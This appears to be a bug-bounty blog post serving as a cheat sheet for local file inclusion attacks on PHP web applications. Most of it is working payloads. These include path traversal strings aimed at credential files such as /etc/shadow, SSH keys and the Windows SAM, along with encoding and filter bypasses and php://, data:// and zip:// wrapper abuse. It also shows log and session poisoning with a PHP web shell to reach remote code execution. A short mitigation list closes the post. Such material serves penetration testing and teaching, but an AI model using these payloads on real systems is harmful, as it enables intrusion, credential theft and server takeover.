
https://medium.com/@SKaif009/%EF%B8%8F-beyond-etc-passwd-lfi-bypass-the-ultimate-guide-5829d1efb600


## Target Files by OS

## Linux

- `/etc/passwd` – User info
- `/etc/shadow` – Password hashes (requires root)
- `/etc/hosts` – Hostname mappings
- `/proc/self/environ` – Environment vars (incl. HTTP headers)
- `/var/log/apache2/access.log`, `error.log` – Used in log poisoning
- `/var/www/html/config.php`, `wp-config.php` – CMS creds
- `.env`, `.htpasswd`, `.bash_history`, `.ssh/id_rsa`

## Windows

- `C:\Windows\win.ini`, `C:\boot.ini`
- `C:\Windows\System32\drivers\etc\hosts`
- `C:\Windows\System32\Config\SAM`, `SYSTEM`, `SECURITY`
- `C:\xampp\apache\logs\access.log`
- `C:\inetpub\wwwroot\web.config`
- `C:\Users\<User>\AppData\Local\Temp\sess_*`

## LFI Payload Techniques

## Basic LFI

/index.php?page=../../../etc/passwd  
/index.php?page=C:\Windows\win.ini

## Bypassing Appended Extensions

**Problem:** App appends `.php`  
**Solution:** Null byte injection (legacy only)

/index.php?page=../../../etc/passwd%00

## Dot Truncation

Trick PHP into ignoring parts of path >4096 bytes.

/index.php?page=../../../etc/passwd...[4096 dots]

## Encoding Variants

Press enter or click to view image in full size

![](https://miro.medium.com/v2/resize:fit:980/1*6MS_D-5KPi2je5cFZHvKpg.png)

## Slashes & Path Obfuscation

....//....//etc/passwd  
..////../..////etc/passwd  
/%5C../%5C../%5C../etc/passwd

## Windows-Specific Tricks

- `..\\..\\Windows\\win.ini`
- `..\\..\\..\\Windows\\System32\\drivers\\etc\\hosts`
- `\\?\C:\Windows\win.ini` (NT-style path)
- `\\localhost\c$\Windows\win.ini` (UNC path)
- `..;/..;/Windows/win.ini` (semicolon bypass)

## Wrapper Exploitation

## `php://filter`

Used to **base64-encode** file contents (for obfuscation or filtered output).

/index.php?page=php://filter/convert.base64-encode/resource=../../config.php

## `data://`

Inject inline payloads directly.

/index.php?page=data://text/plain,<?php phpinfo(); ?>

Base64 variant:

/data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+

## `zip://` + Upload Chain

1. Upload ZIP with a PHP payload
2. Access it using:

/index.php?page=zip://uploads/shell.zip#shell.php

## Chaining to RCE

## 1. Log Poisoning

Inject code via headers:

User-Agent: <?php system($_GET['cmd']); ?>

Access:

?page=/var/log/apache2/access.log&cmd=id

## 2. Session Poisoning

PHP session path: `/tmp/sess_<PHPSESSID>` or `C:\Windows\Temp\sess_*`

1. Inject payload into session
2. Include session file via LFI

## 3. Upload + LFI

Upload file with PHP code disguised as `.jpg`, `.txt`. Include it via:

/index.php?page=uploads/shell.jpg%00

## Bypass Filters

Let’s say the app has these regex filters:

$patterns[0] = '/[^[:print:]]+/';        // Remove non-printables  
$patterns[4] = '/^[\\\\|\/]+/';          // Remove leading slashes  
$patterns[5] = '/^[\.\.\/|\.\.\\\\]+/';  // Remove ../ and ..\

## Bypass Ideas:

- Use alternate encodings: `%2e%2e%2f`, `%c0%ae%c0%ae%c0%af`
- Break traversal up: `..././`, `...\\.\`
- Mix encodings: `..%252f..%252fetc%252fpasswd`
- Try **dot dot slash bombs**:  
    `a/../../../../../etc/passwd...` + `./.` repeated
- PHP Wrappers:  
    `php://filter/convert.base64-encode/resource=index.php`

## Tooling

- **Burp Suite** — Encode and test bypasses
- **ffuf / wfuzz** — Bruteforce file paths
- **Liffy / fimap** — Automated LFI exploitation
- **ParamSpider / Arjun** — Discover LFI parameters
- **LFI Suite** — Enumeration + Exploitation in one

## Mitigation Tips (for defenders)

- Use routing frameworks or strict whitelisting for file includes
- Always validate and sanitize user input
- Disable `allow_url_include`, `allow_url_fopen`
- Use `realpath()` + enforce `open_basedir`
- Secure session and log paths
- Limit access to dangerous wrappers

[

Bug Bounty

](https://medium.com/tag/bug-bounty?source=post_page-----5829d1efb600---------------------------------------)

[

Bug Bounty Tips

](https://medium.com/tag/bug-bounty-tips?source=post_page-----5829d1efb600---------------------------------------)

[

Bug Bounty Writeup

](https://medium.com/tag/bug-bounty-writeup?source=post_page-----5829d1efb600---------------------------------------)

[  
](https://medium.com/tag/bugbounty-writeup?source=post_page-----5829d1efb600---------------------------------------)